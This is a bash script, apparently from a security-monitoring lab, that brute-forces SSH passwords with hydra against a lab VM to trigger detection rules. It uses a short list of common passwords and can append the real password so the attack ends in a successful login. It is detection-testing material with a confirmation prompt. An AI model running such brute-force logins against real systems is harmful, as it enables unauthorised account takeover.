#!/usr/bin/env bash
set -euo pipefail

# Password brute force against an existing account, to trigger rules 2 and 3.
# Requires hydra, and password authentication enabled on the lab VM
# (see the README: "Rules 2 and 3"). Only run it against your own lab VM.
#
# Usage:
#   ./attack_password.sh <vm_public_ip>                 # fails only  -> rule 2
#   ./attack_password.sh <vm_public_ip> <real_password> # fails then success -> rules 2 and 3

if [[ $# -lt 1 || $# -gt 2 ]]; then
  echo "Usage: $0 <vm_public_ip> [real_password]" >&2
  exit 1
fi

target="$1"
real_password="${2:-}"

if [[ ! "$target" =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]]; then
  echo "The target must be an IPv4 address." >&2
  exit 1
fi

if ! command -v hydra >/dev/null 2>&1; then
  echo "hydra is not installed. Install it first (for example: sudo apt install hydra)." >&2
  exit 1
fi

read -r -p "Is $target your own lab VM? Type yes to continue: " answer
if [[ "$answer" != "yes" ]]; then
  echo "Cancelled."
  exit 1
fi

wordlist="$(mktemp)"
trap 'rm -f "$wordlist"' EXIT
printf 'admin\n123456\npassword\nqwerty\nletmein\nwelcome\ndragon\nmonkey\nubuntu\nroot123\nsecret\nchangeme\n' > "$wordlist"

# Append the real password last, so the attack ends on a success (rule 3).
if [[ -n "$real_password" ]]; then
  printf '%s\n' "$real_password" >> "$wordlist"
fi

echo "Attack started: $(date -u '+%Y-%m-%d %H:%M:%S') UTC"
hydra -l assas-user -P "$wordlist" "ssh://${target}" -t 4
echo "Attack finished: $(date -u '+%Y-%m-%d %H:%M:%S') UTC"
